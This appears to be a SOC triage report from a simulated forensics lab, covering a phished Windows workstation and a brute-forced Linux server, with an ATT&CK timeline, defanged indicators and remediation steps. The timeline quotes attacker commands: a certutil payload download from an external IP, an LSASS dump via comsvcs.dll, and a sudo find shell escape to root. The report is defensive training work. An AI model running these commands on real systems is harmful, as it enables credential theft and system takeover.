# SOC Incident Triage Report — Ticket #1088 (Dual-OS Host Forensics)

| Field | Details |
| :--- | :--- |
| **Ticket ID** | SOC-1088 (Simulated Windows & Linux Host Forensics Lab) |
| **Verdict** | **True Positive — Critical Escalation to Incident Response** |
| **Severity** | **Critical** (Macro Phishing + LOLBin Staging + LSASS Credential Dump + Multi-Persistence + PsExec + Linux Root Compromise) |
| **Affected Assets** | `FIN-WS-04` (`10.10.20.44`, Windows Workstation), `prod-web-02` (Linux Server) |
| **Telemetry Sources** | Windows Security Log, System Log, Sysmon (`JSONL`), Linux `/var/log/auth.log` |

---

## 1. Executive Summary

Host forensic log triage confirmed two high-severity compromises:
1. **Windows Workstation (`FIN-WS-04`):** User `CORP\priya.sharma` opened a macro-enabled document (`Q4_Invoice_Urgent.docm`), spawning encoded PowerShell that abused `certutil.exe` to download a disguised binary (`C:\Users\Public\svch0st.exe`) from `45.142.212[.]99`. The attacker established three persistence mechanisms (Registry Run key, Scheduled Task, and rogue local admin `support_adm`), dumped `lsass.exe` credentials via `rundll32.exe` + `comsvcs.dll`, logged in over RDP from `10.10.20.88`, and installed `PSEXESVC`.
2. **Linux Server (`prod-web-02`):** External IP `91.240.118[.]44` brute-forced SSH, compromised account `deploy`, escalated to `root` by abusing a misconfigured `sudo` rule on `/usr/bin/find`, created a hidden `UID=0` backdoor user (`svc_audit`), and replaced `root`'s crontab for persistence.

---

## 2. Attack Timeline & MITRE ATT&CK Mapping

### Part A — Windows (`FIN-WS-04`)

| Time (UTC) | Telemetry | Observed Activity | MITRE ATT&CK |
| :--- | :--- | :--- | :--- |
| `09:12:18` | Sysmon `1` | `WINWORD.EXE` (`Q4_Invoice_Urgent.docm`) spawned `powershell.exe -nop -w hidden -enc ...` | `T1566.001` Phishing Attachment / `T1059.001` PowerShell |
| `09:12:20` | Sysmon `1, 3, 11` | Decoded PowerShell ran `certutil.exe -urlcache -split -f hxxp://45.142.212[.]99/update.exe C:\Users\Public\svch0st.exe` | `T1105` Ingress Tool Transfer / `T1036.005` Masquerading |
| `09:13:44` | Sysmon `13` | `svch0st.exe` set `HKCU\...\Run\WindowsDefenderSync` → `C:\Users\Public\svch0st.exe --silent` | `T1547.001` Registry Run Keys |
| `09:15:11` | Sysmon `1, 10` | `rundll32.exe comsvcs.dll, MiniDump 644 C:\Users\Public\debug.dmp full` accessed `lsass.exe` (`0x1010`) | `T1003.001` OS Credential Dumping: LSASS Memory |
| `09:17:02` | Security `4720, 4732` | Created local user `support_adm` and added to `Administrators` | `T1136.001` Create Local Account |
| `09:17:20` | Security `4698` | Created scheduled task `\CorpHealthCheck` running `svch0st.exe --beacon` | `T1053.005` Scheduled Task |
| `09:20:19` | Security `4625, 4624` | Failed RDP brute force on `Administrator`, then successful RDP (`LogonType 10`) as `support_adm` from `10.10.20.88` | `T1021.001` Remote Desktop Protocol |
| `09:21:10` | System `7045` | Installed service `PSEXESVC` (`%SystemRoot%\PSEXESVC.exe`) as `LocalSystem` | `T1569.002` Service Execution (PsExec) |

### Part B — Linux (`prod-web-02`)

| Time | Telemetry | Observed Activity | MITRE ATT&CK |
| :--- | :--- | :--- | :--- |
| `09:22:01` | `auth.log` | SSH brute force from `91.240.118[.]44` against `root`, `admin`, `deploy` | `T1110` Brute Force |
| `09:22:11` | `auth.log` | `Accepted password for deploy from 91.240.118[.]44` | `T1078` Valid Accounts |
| `09:23:04` | `auth.log` | `sudo` PrivEsc: `deploy` ran `/usr/bin/find . -exec /bin/sh ;` as `root` (GTFOBins) | `T1548.003` Sudo and Sudo Caching |
| `09:23:45` | `auth.log` | Created backdoor root-equivalent user `svc_audit` (`UID=0`, `GID=0`, home `/tmp/.cache_audit`) | `T1136.001` Create Local Account |
| `09:24:10` | `auth.log` | `crontab[2530]: (root) REPLACE (root)` — installed cron persistence | `T1053.003` Cron |

---

## 3. Indicators of Compromise (Defanged)

| Type | Indicator | Context |
| :--- | :--- | :--- |
| **External IP** | `45.142.212[.]99` | Malware payload hosting (`hxxp://45.142.212[.]99/update.exe`) |
| **External IP** | `91.240.118[.]44` | SSH brute-force & compromise source against `prod-web-02` |
| **Internal Pivot IP** | `10.10.20.88` | Source of unauthorized RDP logon (`support_adm`) — **must also be investigated!** |
| **File Path** | `C:\Users\Public\svch0st.exe` | Masqueraded malicious binary |
| **File Path** | `C:\Users\Public\debug.dmp` | LSASS credential memory dump |
| **Rogue Accounts** | `support_adm` (Windows), `svc_audit` (`UID=0`, Linux) | Attacker-created admin/root backdoor accounts |
| **Persistence** | `HKCU\...\Run\WindowsDefenderSync`, `\CorpHealthCheck`, `PSEXESVC`, `root` crontab | Multi-layer host persistence |

---

## 4. Recommended Containment & Remediation

1. **Isolate & Scope:** Immediately EDR-isolate `FIN-WS-04`, `10.10.20.88` (potential internal pivot host), and `prod-web-02`. Capture memory/disk triage before re-imaging.
2. **Credential Reset (Assume Full Credential Exposure):** Because `lsass.exe` was dumped on `FIN-WS-04`, reset passwords and revoke sessions for `CORP\priya.sharma`, any admin/service accounts cached on `FIN-WS-04`, and `deploy` on `prod-web-02`. Delete `support_adm` and `svc_audit`.
3. **Eradicate Persistence & Hardening:**
   - Remove `svch0st.exe`, `debug.dmp`, Registry Run key, `\CorpHealthCheck` task, `PSEXESVC`, and malicious `root` cron entries (or rebuild both hosts from known-good images).
   - **Prevent Recurrence:** Block Office macros from the internet, enable **Credential Guard / LSA Protection (`RunAsPPL`)**, disable password-based SSH on Linux (enforce SSH keys + fail2ban/VPN), and audit `/etc/sudoers` to eliminate GTFOBins (`find`, `vim`, `python`) `sudo` entries.
